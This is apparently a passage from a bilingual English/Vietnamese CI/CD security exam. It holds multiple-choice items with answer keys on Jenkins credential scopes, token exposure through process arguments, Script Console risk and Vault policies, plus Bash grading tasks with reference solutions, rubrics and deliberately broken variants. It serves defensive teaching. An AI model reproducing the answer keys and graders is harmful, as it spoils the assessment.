     "Chuyển <code>agent-ssh-key</code> sang một Domain riêng ở kho gốc là đủ chặn pipeline mượn nó; còn trùng ID sẽ được Jenkins tự động hợp nhất an toàn."
    ],
    [
     "Jobs in <code>/doi-web</code> never inherit from <code>/</code>, so neither mistake affects <code>/doi-web</code> builds.",
     "Job ở <code>/doi-web</code> không kế thừa từ <code>/</code>, nên cả hai lỗi không ảnh hưởng <code>/doi-web</code>."
    ]
   ],
   "so_dung": 1,
   "gtEn": "Scope <code>System</code> restricts a credential to Jenkins itself (such as controller-to-agent SSH connections), whereas <code>Global</code> makes it bindable by pipelines in that store and below. Domains do not enforce access control. Meanwhile, Jenkins resolves credentials walking up from the job's folder to <code>/</code> and silently selects one entry on duplicate IDs, so a job can log into the wrong registry account without any failure.",
   "gtVi": "Phạm vi <code>System</code> giữ credential cho riêng việc của Jenkins (như nối SSH tới agent), còn <code>Global</code> cho phép các pipeline ở tầng đó và bên dưới mượn được; Domain không phải hàng rào phân quyền. Ngoài ra, job tìm credential từ folder của nó ngược lên <code>/</code> và khi trùng ID thì Jenkins không báo lỗi mà âm thầm lấy một bản, rất dễ dùng nhầm tài khoản trong khi build vẫn xanh."
  },
  {
   "ch": 4,
   "nguon": "jgc-4-3-ro-ri",
   "en": "<p>Inside <code>withCredentials([string(credentialsId: 'api-token', variable: 'API_TOKEN')])</code>, a developer switches from double quotes to single quotes:</p><pre><code>sh 'curl -sS -H \"Authorization: Bearer $API_TOKEN\" https://api.example.invalid/deploy'</code></pre><p>The Groovy interpolation warning disappears. On a shared multi-executor Linux agent where another job can inspect process arguments (<code>ps</code>), can the token still be exposed, and how do you avoid putting it on <code>curl</code>'s command line?</p>",
   "vi": "<p>Bên trong <code>withCredentials([string(credentialsId: 'api-token', variable: 'API_TOKEN')])</code>, một lập trình viên đã đổi từ nháy kép sang nháy đơn:</p><pre><code>sh 'curl -sS -H \"Authorization: Bearer $API_TOKEN\" https://api.example.invalid/deploy'</code></pre><p>Cảnh báo nội suy chuỗi Groovy biến mất. Trên agent Linux nhiều executor dùng chung nơi job khác đọc được danh sách tiến trình (<code>ps</code>), token có còn lộ không và tránh đưa nó lên dòng lệnh <code>curl</code> thế nào?</p>",
   "pa": [
    [
     "Yes—<code>curl</code> still gets the expanded token as a CLI argument visible in <code>ps</code>; pipe it via <code>printf ... | curl -sS -K -</code> with <code>set +x</code>.",
     "Vẫn lộ—<code>curl</code> vẫn nhận token thật trên đối số dòng lệnh mà <code>ps</code> đọc được; truyền qua stdin bằng <code>printf ... | curl -sS -K -</code> kèm <code>set +x</code>."
    ],
    [
     "No—using single quotes in Groovy hides shell-expanded variables from the operating system's process table (<code>ps</code>) for every child command.",
     "Không còn lộ—dùng nháy đơn trong Groovy sẽ giấu mọi biến shell đã mở rộng khỏi bảng tiến trình (<code>ps</code>) của hệ điều hành cho tất cả lệnh con."
    ],
    [
     "Yes—<code>curl</code> prints request headers including <code>Authorization</code> to stdout by default unless you replace <code>-sS</code> with <code>-v</code>.",
     "Vẫn lộ—<code>curl</code> mặc định in toàn bộ header request gồm cả <code>Authorization</code> ra màn hình trừ khi đổi cờ <code>-sS</code> thành <code>-v</code>."
    ],
    [
     "No—Jenkins's Credentials Binding plugin automatically masks secret strings inside Linux <code>/proc</code> command lines while the <code>sh</code> step runs.",
     "Không còn lộ—plugin Credentials Binding của Jenkins tự động che các chuỗi bí mật ngay trong dòng lệnh ở <code>/proc</code> của Linux khi bước <code>sh</code> chạy."
    ]
   ],
   "so_dung": 1,
   "gtEn": "Single quotes stop Groovy from interpolating the token into the script text and prevent command injection, but once the shell executes <code>curl -H \"Authorization: Bearer $API_TOKEN\"</code>, the expanded token becomes a process argument visible to <code>ps</code>. Piping a config line from the shell builtin <code>printf</code> into <code>curl -K -</code> (with <code>set +x</code>) keeps the token off the command line. Passing <code>-v</code> actually makes leaking worse by printing headers to logs.",
   "gtVi": "Nháy đơn giúp Groovy không dán bí mật vào nội dung script và tránh chèn lệnh, nhưng khi shell chạy <code>curl -H \"Authorization: Bearer $API_TOKEN\"</code> thì token thật vẫn nằm trên đối số dòng lệnh của tiến trình <code>curl</code> nên <code>ps</code> đọc được. Truyền header qua đầu vào chuẩn bằng lệnh nội tại <code>printf</code> vào <code>curl -K -</code> (kèm <code>set +x</code>) giúp token không xuất hiện trên dòng lệnh; còn thêm <code>-v</code> lại làm in nguyên header ra log."
  },
  {
   "ch": 4,
   "nguon": "jgc-4-3-ro-ri",
   "en": "<p>Reviewing nginx reverse-proxy logs in front of Jenkins, you spot <code>10.0.0.12 - - [08/Dec/2026:11:15:07 +0700] \"POST /script HTTP/1.1\" 200 4021</code>. Around the same time, you learn an intern was granted <code>Overall/Administer</code> just to install a plugin. Which assessment is accurate?</p>",
   "vi": "<p>Đọc access log của reverse proxy nginx trước Jenkins, bạn thấy dòng <code>10.0.0.12 - - [08/Dec/2026:11:15:07 +0700] \"POST /script HTTP/1.1\" 200 4021</code>. Cùng lúc đó bạn biết một thực tập sinh từng được cấp <code>Overall/Administer</code> chỉ để cài plugin. Nhận định nào chính xác?</p>",
   "pa": [
    [
     "<code>Overall/Administer</code> opens Script Console (OS commands and secret decryption); <code>-</code> may be a cookie session—check Audit Trail and treat all controller secrets as exposed.",
     "<code>Overall/Administer</code> mở luôn Script Console (chạy lệnh và giải mã bí mật); <code>-</code> có thể là phiên cookie—tra Audit Trail và coi mọi bí mật controller đã lộ."
    ],
    [
     "User <code>-</code> in nginx logs proves an unauthenticated anonymous visitor executed <code>/script</code> without logging in, so turning off anonymous read access is enough to close the hole.",
     "Dấu <code>-</code> trong log nginx chứng tỏ khách vô danh chưa đăng nhập đã chạy được <code>/script</code>, nên chỉ cần tắt quyền đọc vô danh là đủ bịt lỗ hổng bảo mật."
    ],
    [
     "<code>POST /script</code> executes Groovy inside the Pipeline sandbox, so even an admin running code there cannot decrypt credentials stored in other teams' folders.",
     "<code>POST /script</code> chạy mã Groovy bên trong sandbox của Pipeline, nên kể cả quản trị viên chạy mã ở đó cũng không giải mã được credential ở folder đội khác."
    ],
    [
     "Rotating only the single credential used by the intern's job is sufficient, because Script Console cannot read credentials outside the caller's assigned folder.",
     "Chỉ cần đổi đúng một credential mà job của thực tập sinh đang dùng là đủ, vì Script Console không đọc được credential ngoài folder người đó được gán."
    ]
   ],
   "so_dung": 1,
   "gtEn": "<code>Overall/Administer</code> bundles plugin installation with Script Console (<code>/script</code>), which runs unrestricted Groovy directly on the controller JVM and can decrypt every configured credential. In nginx logs, <code>-</code> only indicates that no HTTP Basic user was sent—it may be a browser session cookie from form/SSO login rather than anonymous access. Correlate with Audit Trail and VPN/SSO logs, and if unauthorized Script Console execution is confirmed, rotate all controller credentials and API tokens.",
   "gtVi": "Quyền <code>Overall/Administer</code> đi liền với Script Console (<code>/script</code>), nơi chạy mã Groovy không sandbox ngay trên tiến trình controller và giải mã được toàn bộ credential. Dấu <code>-</code> trong access log nginx chỉ cho biết request không gửi user HTTP Basic—có thể là phiên đăng nhập form/SSO bằng session cookie chứ không chứng minh khách vô danh. Cần đối chiếu Audit Trail với nhật ký IP/SSO, và nếu nghi có người lạ chạy Script Console thì phải coi mọi bí mật và API token trên controller đều đã lộ."
  },
  {
   "ch": 4,
   "nguon": "jgc-4-4-ben-ngoai",
   "en": "<p>A team on GitLab Free wants a job to read staging secrets from HashiCorp Vault (KV v2 engine mounted at <code>secret/</code>). They copy <code>secrets: { DATABASE_URL: { vault: labflow/staging/DATABASE_URL@secret } }</code> into <code>.gitlab-ci.yml</code> and write this Vault policy:</p><pre><code>path \"secret/labflow/staging\" {\n  capabilities = [\"read\"]\n}</code></pre><p>What two mistakes will break this setup?</p>",
   "vi": "<p>Một đội dùng GitLab gói Free muốn job đọc bí mật staging từ HashiCorp Vault (engine KV v2 gắn ở <code>secret/</code>). Họ chép khối <code>secrets: { DATABASE_URL: { vault: labflow/staging/DATABASE_URL@secret } }</code> vào <code>.gitlab-ci.yml</code> và viết chính sách Vault:</p><pre><code>path \"secret/labflow/staging\" {\n  capabilities = [\"read\"]\n}</code></pre><p>Hai lỗi nào sẽ làm cấu hình này không chạy được?</p>",
   "pa": [
    [
     "<code>secrets:</code> needs GitLab Premium/Ultimate (Free uses <code>id_tokens:</code> plus a script), and KV v2 policies require <code>/data/</code> (<code>secret/data/labflow/staging</code>).",
     "<code>secrets:</code> đòi gói Premium/Ultimate (Free dùng <code>id_tokens:</code> kèm script), còn chính sách KV v2 bắt buộc có <code>/data/</code> (<code>secret/data/labflow/staging</code>)."
    ],
    [
     "<code>id_tokens:</code> requires GitLab Premium/Ultimate while <code>secrets:</code> works on Free, and KV v2 policies must omit <code>data/</code> because Vault inserts it automatically.",
     "<code>id_tokens:</code> mới đòi gói Premium/Ultimate còn <code>secrets:</code> dùng được ở Free, và chính sách KV v2 phải bỏ <code>data/</code> vì Vault tự chèn thêm."
    ],
    [
     "<code>secrets:</code> works on GitLab Free once <code>file: false</code> is added, and KV v2 policies require <code>capabilities = [\"list\"]</code> instead of <code>[\"read\"]</code> to read one key.",
     "<code>secrets:</code> chạy được trên gói Free khi thêm <code>file: false</code>, và chính sách KV v2 đòi <code>capabilities = [\"list\"]</code> thay cho <code>[\"read\"]</code> để đọc một khoá."
    ],
    [
     "Vault rejects GitLab JWT tokens on the Free tier unless <code>bound_issuer</code> is left empty and an AppRole <code>secret_id</code> is sent in the same login call.",
     "Vault từ chối JWT của GitLab gói Free trừ khi để trống <code>bound_issuer</code> và gửi kèm <code>secret_id</code> của AppRole trong cùng yêu cầu đăng nhập."
    ]
   ],
   "so_dung": 1,
   "gtEn": "GitLab's native <code>secrets:</code> Vault integration is a Premium/Ultimate feature, whereas <code>id_tokens:</code> is available on Free so a small script can exchange the OIDC JWT with Vault directly. In addition, Vault KV v2 separates CLI shorthand (<code>vault kv put secret/labflow/staging</code>) from the HTTP API and HCL policy path, which requires <code>data/</code> (<code>secret/data/labflow/staging</code>) for reads.",
   "gtVi": "Từ khoá <code>secrets:</code> kết nối Vault sẵn của GitLab chỉ có từ gói Premium/Ultimate; trên gói Free bạn dùng <code>id_tokens:</code> (có sẵn ở Free) rồi viết script đổi JWT lấy bí mật từ Vault. Ngoài ra, với KV v2 của Vault, lệnh CLI viết gọn <code>secret/labflow/staging</code> nhưng đường dẫn API và chính sách HCL bắt buộc có <code>data/</code> (<code>secret/data/labflow/staging</code>)."
  }
 ],
 "lap_trinh": [
  {
   "id": "PT1-A",
   "points": 4,
   "en": "<p>Write a Bash function <code>plan_queue</code> (compatible with Bash 3.2 and POSIX <code>awk</code>) that simulates Jenkins agent selection and queue wait diagnostics, plus a controller isolation check.</p><p><strong>Signature:</strong> <code>plan_queue \"$agents_text\" \"$queue_text\"</code></p><ul><li><strong>Agents input (<code>$1</code>):</strong> lines in the format <code>name|status|executors|usage|labels</code>. Trim leading/trailing spaces on every line and field. Ignore blank lines and lines starting with <code>#</code>. Agent names are unique. <code>status</code> is <code>online</code> or <code>offline</code>; <code>executors</code> is a non-negative integer; <code>usage</code> is <code>any</code> or <code>exclusive</code>; <code>labels</code> is a comma-separated list (trim each label, ignore empty tokens). Every agent also implicitly carries its own <code>name</code> as a label.</li><li><strong>Queue input (<code>$2</code>):</strong> lines in the format <code>build_id|expr</code>, processed in input order (FIFO). Trim lines/fields and ignore blank lines or <code>#</code> comments. Every non-comment queue line contains <code>|</code> (an empty <code>expr</code> still includes a trailing <code>|</code>, e.g. <code>d2 |</code>). Only when the entire trimmed <code>expr</code> is empty or literally <code>any</code> does it match every agent with <code>usage == any</code> (never <code>exclusive</code>). Otherwise, <code>expr</code> is split on <code>&amp;&amp;</code> into terms (treating <code>any</code> as an ordinary label if combined with <code>&amp;&amp;</code>, and ignoring any empty term if present); each trimmed term is either <code>lbl</code> (agent must have <code>lbl</code>) or <code>!lbl</code> (trimming optional whitespace after <code>!</code>; agent must NOT have <code>lbl</code>). All terms must match. Valid inputs contain no empty terms or bare <code>!</code>.</li><li><strong>Dispatch rule (per build):</strong> Among matching agents that are <code>online</code> with <code>used &lt; executors</code>, pick the one with the most free executors (<code>executors - used</code>), breaking ties by lexicographically smallest <code>name</code> in ASCII (<code>LC_ALL=C</code>). If found, assign 0-based <code>slot = used</code>, increment <code>used</code>, and print:<br><code>RUN &lt;build_id&gt; -&gt; &lt;agent_name&gt;#&lt;slot&gt;</code></li><li><strong>Wait rule:</strong> If no agent can run the build, print one line using the first matching reason in this priority order:<br>1) <code>WAIT &lt;build_id&gt; : NO_MATCH</code> (zero agents match <code>expr</code>)<br>2) <code>WAIT &lt;build_id&gt; : ALL_OFFLINE</code> (all matching agents are <code>offline</code>)<br>3) <code>WAIT &lt;build_id&gt; : NO_EXECUTOR</code> (at least one matching agent is <code>online</code>, but every online matching agent has <code>executors == 0</code>)<br>4) <code>WAIT &lt;build_id&gt; : BUSY</code> (at least one online matching agent has <code>executors &gt; 0</code>, all currently occupied)</li><li><strong>Summary line:</strong> After all builds, print:<br><code>SUMMARY run=&lt;R&gt; wait=&lt;W&gt; builtin_warn=&lt;YES|NO&gt;</code><br>where <code>builtin_warn=YES</code> if an agent named <code>built-in</code> is <code>online</code> with <code>executors &gt; 0</code>, otherwise <code>NO</code>.</li></ul>",
   "vi": "<p>Viết hàm Bash <code>plan_queue</code> (chạy được trên Bash 3.2 và <code>awk</code> chuẩn POSIX) mô phỏng việc Jenkins ghép build với agent, giải thích lý do chờ trong hàng đợi và kiểm tra cô lập controller.</p><p><strong>Chữ ký hàm:</strong> <code>plan_queue \"$agents_text\" \"$queue_text\"</code></p><ul><li><strong>Bảng agent (<code>$1</code>):</strong> mỗi dòng dạng <code>name|status|executors|usage|labels</code>. Cắt khoảng trắng đầu/cuối mỗi dòng và mỗi trường; bỏ dòng rỗng và dòng bắt đầu bằng <code>#</code>. Tên các agent là duy nhất (không trùng). <code>status</code> là <code>online</code> hoặc <code>offline</code>; <code>executors</code> là số nguyên không âm; <code>usage</code> là <code>any</code> hoặc <code>exclusive</code>; <code>labels</code> là danh sách nhãn cách nhau bằng dấu phẩy (cắt khoảng trắng, bỏ mục rỗng). Mỗi agent luôn tự mang thêm chính <code>name</code> của nó làm một nhãn.</li><li><strong>Hàng đợi build (<code>$2</code>):</strong> mỗi dòng dạng <code>build_id|expr</code>, xử lý đúng theo thứ tự đầu vào (FIFO). Cắt khoảng trắng và bỏ dòng rỗng hoặc dòng bắt đầu bằng <code>#</code>. Mỗi dòng hàng đợi hợp lệ đều có dấu <code>|</code> (khi <code>expr</code> rỗng vẫn có dấu <code>|</code> ở cuối, vd <code>d2 |</code>). Chỉ khi toàn bộ <code>expr</code> (sau khi cắt khoảng trắng) rỗng hoặc đúng bằng <code>any</code> thì mới khớp mọi agent có <code>usage == any</code> (không khớp <code>exclusive</code>). Trong mọi trường hợp khác, tách <code>expr</code> theo <code>&amp;&amp;</code> thành các điều kiện (nếu <code>any</code> đi cùng <code>&amp;&amp;</code> thì coi <code>any</code> là nhãn thường; bỏ qua điều kiện rỗng nếu có); mỗi điều kiện sau khi cắt khoảng trắng là <code>lbl</code> (agent phải có nhãn <code>lbl</code>) hoặc <code>!lbl</code> (cắt khoảng trắng thừa sau <code>!</code> nếu có; agent KHÔNG được có nhãn <code>lbl</code>). Mọi điều kiện phải cùng đúng. Dữ liệu đầu vào hợp lệ không chứa điều kiện rỗng hay dấu <code>!</code> đứng một mình.</li><li><strong>Quy tắc chọn máy (cho từng build):</strong> Trong các agent khớp <code>expr</code>, đang <code>online</code> và còn suất (<code>used &lt; executors</code>), chọn máy có nhiều suất trống nhất (<code>executors - used</code>); nếu bằng nhau thì chọn <code>name</code> nhỏ hơn theo thứ tự ASCII (<code>LC_ALL=C</code>). Nếu chọn được, cấp suất <code>slot = used</code> (đếm từ 0), tăng <code>used</code> thêm 1 và in:<br><code>RUN &lt;build_id&gt; -&gt; &lt;agent_name&gt;#&lt;slot&gt;</code></li><li><strong>Quy tắc báo chờ:</strong> Nếu không chạy được, in đúng một dòng theo thứ tự ưu tiên sau:<br>1) <code>WAIT &lt;build_id&gt; : NO_MATCH</code> (không agent nào khớp <code>expr</code>)<br>2) <code>WAIT &lt;build_id&gt; : ALL_OFFLINE</code> (mọi agent khớp đều <code>offline</code>)<br>3) <code>WAIT &lt;build_id&gt; : NO_EXECUTOR</code> (có agent khớp đang <code>online</code> nhưng mọi agent khớp đang online đều có <code>executors == 0</code>)<br>4) <code>WAIT &lt;build_id&gt; : BUSY</code> (có agent khớp đang online với <code>executors &gt; 0</code> nhưng đều đã kín suất)</li><li><strong>Dòng tổng kết:</strong> Sau khi duyệt hết hàng đợi, in:<br><code>SUMMARY run=&lt;R&gt; wait=&lt;W&gt; builtin_warn=&lt;YES|NO&gt;</code><br>trong đó <code>builtin_warn=YES</code> khi có agent tên <code>built-in</code> đang <code>online</code> và có <code>executors &gt; 0</code>, ngược lại là <code>NO</code>.</li></ul>",
   "cho": "set -euo pipefail\n\nAGENTS_1=$(cat <<'EOF'\n# Standard setup: built-in isolated at 0 executors\nbuilt-in     | online  | 0 | any       |\nagent-a      | online  | 1 | any       | linux, container\nagent-b      | online  | 2 | any       | linux\nagent-deploy | online  | 1 | exclusive | linux, deploy\nagent-gpu    | offline | 1 | any       | linux, gpu\nEOF\n)\n\nQUEUE_1=$(cat <<'EOF'\n# Incoming builds\nb1 | linux\nb2 | linux\nb3 | linux && !container\nb4 | any\nb5 | linux && gpu\nb6 | agent-deploy\nb7 | macos\nEOF\n)\n\nAGENTS_2=$(cat <<'EOF'\n  # Dirty whitespace, comments, and unsafe built-in node\n  built-in | online | 2 | any |\n  win-zero | online | 0 | any | windows\n\n  prod-box | online | 1 | exclusive | prod, linux\nEOF\n)\n\nQUEUE_2=$(cat <<'EOF'\n\n  d1 | windows\n  d2 |\n  d3 | prod && !windows\nEOF\n)\n\nAGENTS_3=$(cat <<'EOF'\nbuilt-in | offline | 2 | any |\nsec-1    | online  | 1 | exclusive | release\nEOF\n)\n\nQUEUE_3=$(cat <<'EOF'\ne1 | any\ne2 | linux\nEOF\n)",
   "viet": "plan_queue() {\n  # write your solution here\n  :\n}",
   "chay": "echo \"=== CASE 1 ===\"\nplan_queue \"$AGENTS_1\" \"$QUEUE_1\"\necho \"=== CASE 2 ===\"\nplan_queue \"$AGENTS_2\" \"$QUEUE_2\"\necho \"=== CASE 3 ===\"\nplan_queue \"$AGENTS_3\" \"$QUEUE_3\"",
   "giai": "plan_queue() {\n  printf '%s\\n===QUEUE===\\n%s\\n' \"$1\" \"$2\" | LC_ALL=C awk '\n    function trim(s) {\n      sub(/^[ \\t\\r]+/, \"\", s)\n      sub(/[ \\t\\r]+$/, \"\", s)\n      return s\n    }\n    function has_lbl(idx, lbl) {\n      return index(albls[idx], \",\" lbl \",\") > 0\n    }\n    function matches_expr(idx, expr,    n, i, tok, neg, lbl) {\n      if (expr == \"\" || expr == \"any\") {\n        return ausage[idx] == \"any\"\n      }\n      n = split(expr, parts, \"&&\")\n      for (i = 1; i <= n; i++) {\n        tok = trim(parts[i])\n        if (tok == \"\") continue\n        neg = 0\n        if (substr(tok, 1, 1) == \"!\") {\n          neg = 1\n          lbl = trim(substr(tok, 2))\n        } else {\n          lbl = tok\n        }\n        if (neg && has_lbl(idx, lbl)) return 0\n        if (!neg && !has_lbl(idx, lbl)) return 0\n      }\n      return 1\n    }\n    BEGIN {\n      mode = \"agents\"\n      acnt = 0\n      run_cnt = 0\n      wait_cnt = 0\n      builtin_warn = \"NO\"\n    }\n    $0 == \"===QUEUE===\" {\n      mode = \"queue\"\n      next\n    }\n    {\n      line = trim($0)\n      if (line == \"\" || substr(line, 1, 1) == \"#\") next\n      if (mode == \"agents\") {\n        split(line, f, \"|\")\n        acnt++\n        aname[acnt] = trim(f[1])\n        astat[acnt] = trim(f[2])\n        aexec[acnt] = trim(f[3]) + 0\n        ausage[acnt] = trim(f[4])\n        aused[acnt] = 0\n        raw = trim(f[5])\n        s = \",\" aname[acnt] \",\"\n        m = split(raw, ls, \",\")\n        for (k = 1; k <= m; k++) {\n          t = trim(ls[k])\n          if (t != \"\") s = s t \",\"\n        }\n        albls[acnt] = s\n        if (aname[acnt] == \"built-in\" && astat[acnt] == \"online\" && aexec[acnt] > 0) {\n          builtin_warn = \"YES\"\n        }\n      } else {\n        pos = index(line, \"|\")\n        bid = trim(substr(line, 1, pos - 1))\n        expr = trim(substr(line, pos + 1))\n        matched = 0\n        online_matched = 0\n        online_with_exec = 0\n        best = 0\n        best_free = -1\n        for (i = 1; i <= acnt; i++) {\n          if (!matches_expr(i, expr)) continue\n          matched++\n          if (astat[i] == \"online\") {\n            online_matched++\n            if (aexec[i] > 0) {\n              online_with_exec++\n              free = aexec[i] - aused[i]\n              if (free > 0) {\n                if (best == 0 || free > best_free || (free == best_free && aname[i] < aname[best])) {\n                  best = i\n                  best_free = free\n                }\n              }\n            }\n          }\n        }\n        if (best > 0) {\n          slot = aused[best]\n          aused[best]++\n          run_cnt++\n          printf \"RUN %s -> %s#%d\\n\", bid, aname[best], slot\n        } else {\n          wait_cnt++\n          if (matched == 0) reason = \"NO_MATCH\"\n          else if (online_matched == 0) reason = \"ALL_OFFLINE\"\n          else if (online_with_exec == 0) reason = \"NO_EXECUTOR\"\n          else reason = \"BUSY\"\n          printf \"WAIT %s : %s\\n\", bid, reason\n        }\n      }\n    }\n    END {\n      printf \"SUMMARY run=%d wait=%d builtin_warn=%s\\n\", run_cnt, wait_cnt, builtin_warn\n    }\n  '\n}",
   "rubric": [
    [
     "parse",
     "Parses dirty agent/queue tables, trims fields, ignores blanks/comments, adds implicit agent name label",
     "Đọc đúng bảng agent/hàng đợi có khoảng trắng thừa và chú thích, tự thêm tên agent làm nhãn",
     1
    ],
    [
     "match",
     "Evaluates any/empty with exclusive usage exclusion plus && and !label expressions accurately",
     "Đánh giá đúng biểu thức rỗng/any (trừ máy exclusive) cùng toán tử && và !label",
     1
    ],
    [
     "select",
     "Selects online agent with most free executors, ASCII name tie-break, and tracks 0-based slot usage",
     "Chọn đúng agent online nhiều suất trống nhất, hoà theo tên ASCII và đếm suất từ 0",
     1
    ],
    [
     "wait_summary",
     "Reports exact WAIT reasons (NO_MATCH, ALL_OFFLINE, NO_EXECUTOR, BUSY) and SUMMARY builtin_warn",
     "Báo đúng mã lý do WAIT và dòng SUMMARY kèm cảnh báo built-in",
     1
    ]
   ],
   "sai": [
    [
     "missing_implicit_name_label",
     "s = \",\" aname[acnt] \",\"",
     "s = \",\""
    ],
    [
     "ignore_exclusive_usage",
     "return ausage[idx] == \"any\"",
     "return 1"
    ],
    [
     "first_match_not_most_free",
     "if (best == 0 || free > best_free || (free == best_free && aname[i] < aname[best]))",
     "if (best == 0)"
    ],
    [
     "broken_negation",
     "if (neg && has_lbl(idx, lbl)) return 0",
     "if (neg && !has_lbl(idx, lbl)) return 0"
    ],
    [
     "builtin_warn_ignores_offline",
     "if (aname[acnt] == \"built-in\" && astat[acnt] == \"online\" && aexec[acnt] > 0)",
     "if (aname[acnt] == \"built-in\" && aexec[acnt] > 0)"
    ]
   ],
   "dung": [
    [
     "sed_preclean_and_alt_tiebreak",
     "printf '%s\\n===QUEUE===\\n%s\\n' \"$1\" \"$2\" | LC_ALL=C awk '",
     "printf '%s\\n===QUEUE===\\n%s\\n' \"$1\" \"$2\" | sed '/^[[:space:]]*$/d; /^[[:space:]]*#/d' | LC_ALL=C awk '"
    ]
   ],
   "ket_qua": "=== CASE 1 ===\nRUN b1 -> agent-b#0\nRUN b2 -> agent-a#0\nRUN b3 -> agent-b#1\nWAIT b4 : BUSY\nWAIT b5 : ALL_OFFLINE\nRUN b6 -> agent-deploy#0\nWAIT b7 : NO_MATCH\nSUMMARY run=4 wait=3 builtin_warn=NO\n=== CASE 2 ===\nWAIT d1 : NO_EXECUTOR\nRUN d2 -> built-in#0\nRUN d3 -> prod-box#0\nSUMMARY run=2 wait=1 builtin_warn=YES\n=== CASE 3 ===\nWAIT e1 : ALL_OFFLINE\nWAIT e2 : NO_MATCH\nSUMMARY run=0 wait=2 builtin_warn=NO"
  },
  {
   "id": "PT1-B",
   "points": 4,
   "en": "<p>Write two Bash functions (compatible with Bash 3.2 and POSIX <code>awk</code>) for Jenkins credential auditing:</p><ol><li><strong><code>resolve_creds \"$store_text\" \"$req_text\"</code></strong><ul><li><strong>Store input (<code>$1</code>):</strong> lines <code>folder|id|kind|scope</code>. Trim lines/fields; ignore blanks and <code>#</code> comments. Strip a single trailing <code>/</code> (if present) from non-root folders (e.g., <code>/team-web/</code> becomes <code>/team-web</code>; folder paths contain no consecutive slashes). <code>kind</code> is <code>secret-text</code>, <code>username-password</code>, <code>secret-file</code>, or <code>ssh</code>. <code>scope</code> is <code>global</code> or <code>system</code>.</li><li><strong>Requests input (<code>$2</code>):</strong> lines <code>job_path|binding|cred_id</code>. Trim lines/fields; ignore blanks and <code>#</code> comments. A job's ancestor folders start at its parent folder and walk up to <code>/</code> inclusive (e.g., <code>/team-web/prod/deploy</code> checks <code>/team-web/prod</code>, <code>/team-web</code>, <code>/</code>; <code>/top-job</code> checks <code>/</code>). Sibling and child folders are never visible.</li><li><strong>Binding-to-kind map:</strong> <code>string</code> &rarr; <code>secret-text</code>, <code>usernamePassword</code> &rarr; <code>username-password</code>, <code>file</code> &rarr; <code>secret-file</code>, <code>sshUserPrivateKey</code> &rarr; <code>ssh</code>. Any unknown binding matches no store <code>kind</code> (yielding <code>WRONG_KIND</code> if rule 4 is reached).</li><li><strong>Decision (first matching rule wins):</strong> Collect store entries with <code>id == cred_id</code> in any ancestor folder of <code>job_path</code>.<br>1) 0 matches &rarr; <code>DENY &lt;job_path&gt; &lt;cred_id&gt; NOT_FOUND</code><br>2) All matches have <code>scope == system</code> &rarr; <code>DENY &lt;job_path&gt; &lt;cred_id&gt; SYSTEM_SCOPE</code><br>3) More than 1 <code>global</code> match &rarr; <code>WARN &lt;job_path&gt; &lt;cred_id&gt; DUPLICATE_ID</code><br>4) Single <code>global</code> match has wrong <code>kind</code> &rarr; <code>DENY &lt;job_path&gt; &lt;cred_id&gt; WRONG_KIND</code><br>5) Otherwise &rarr; <code>ALLOW &lt;job_path&gt; &lt;cred_id&gt; &lt;matched_folder&gt;</code></li><li>Sort all output lines of <code>resolve_creds</code> with <code>LC_ALL=C sort</code>.</li></ul></li><li><strong><code>scan_sh_leaks \"$jenkinsfile_text\"</code></strong><ul><li>Line numbers start at 1. Ignore comment lines whose first non-whitespace characters are <code>//</code>.</li><li>Collect secret variable names declared anywhere in non-comment lines via <code>variable</code>, <code>passwordVariable</code>, or <code>keyFileVariable</code> followed by <code>:</code> and a single-quoted <code>'NAME'</code>, allowing optional spaces/tabs around <code>:</code> (<code>NAME</code> matches <code>[A-Za-z_][A-Za-z0-9_]*</code>).</li><li>Scan single-line double-quoted shell steps whose trimmed line starts with <code>sh</code>, one or more spaces/tabs, and <code>\"</code> (skip <code>sh '...'</code>, <code>sh(\"...\")</code>, and <code>sh script: \"...\"</code>; valid inputs do not use single-line triple-quoted <code>sh \"\"\"...\"\"\"</code> or extra double-quoted arguments such as <code>label: \"...\"</code> on the same line). Extract the content from that opening <code>\"</code> to the last <code>\"</code> on the line, remove escaped <code>\\$</code>, then find all remaining unescaped Groovy interpolations matching <code>${...}</code> (non-empty content up to <code>}</code>) or <code>$IDENT</code> (<code>[A-Za-z_][A-Za-z0-9_]*</code>).</li><li>An interpolation counts as referencing a collected secret variable <code>NAME</code> only when it is <code>${NAME}</code>, <code>${env.NAME}</code>, or <code>$NAME</code> (expressions like <code>${X.trim()}</code> or unbraced <code>$env.NAME</code> do not match a secret name and instead count as non-secret interpolations). If one or more secret variables are referenced, print <code>LINE &lt;lineno&gt; SECRET_LEAK &lt;vars&gt;</code> where <code>&lt;vars&gt;</code> is the unique secret names sorted in ASCII order and joined by <code>,</code>. Else if any unescaped interpolation is present, print <code>LINE &lt;lineno&gt; CMD_INJECTION</code>.</li><li>If the file has no findings, print <code>CLEAN</code>.</li></ul></li></ol>",
   "vi": "<p>Viết hai hàm Bash (chạy được trên Bash 3.2 và <code>awk</code> chuẩn POSIX) để rà soát kho credential và lỗi rò bí mật trong Jenkinsfile:</p><ol><li><strong><code>resolve_creds \"$store_text\" \"$req_text\"</code></strong><ul><li><strong>Kho credential (<code>$1</code>):</strong> mỗi dòng dạng <code>folder|id|kind|scope</code>. Cắt khoảng trắng đầu/cuối dòng và trường; bỏ dòng rỗng và dòng <code>#</code>. Bỏ một dấu <code>/</code> thừa (nếu có) ở cuối tên folder khác gốc (vd <code>/team-web/</code> thành <code>/team-web</code>; đường dẫn không chứa nhiều dấu <code>/</code> liên tiếp). <code>kind</code> gồm <code>secret-text</code>, <code>username-password</code>, <code>secret-file</code>, <code>ssh</code>; <code>scope</code> là <code>global</code> hoặc <code>system</code>.</li><li><strong>Yêu cầu từ job (<code>$2</code>):</strong> mỗi dòng dạng <code>job_path|binding|cred_id</code>. Cắt khoảng trắng, bỏ dòng rỗng và <code>#</code>. Các folder tổ tiên của job đi từ folder cha trực tiếp ngược lên tới <code>/</code> (vd <code>/team-web/prod/deploy</code> xét <code>/team-web/prod</code>, <code>/team-web</code>, <code>/</code>; <code>/top-job</code> xét <code>/</code>). Không nhìn sang folder anh em hay folder con.</li><li><strong>Ánh xạ binding &rarr; kind:</strong> <code>string</code> &rarr; <code>secret-text</code>, <code>usernamePassword</code> &rarr; <code>username-password</code>, <code>file</code> &rarr; <code>secret-file</code>, <code>sshUserPrivateKey</code> &rarr; <code>ssh</code>. Mọi binding ngoài bốn loại trên không khớp <code>kind</code> nào (cho <code>WRONG_KIND</code> nếu tới quy tắc 4).</li><li><strong>Quyết định (theo đúng thứ tự ưu tiên):</strong> Gom các bản ghi có <code>id 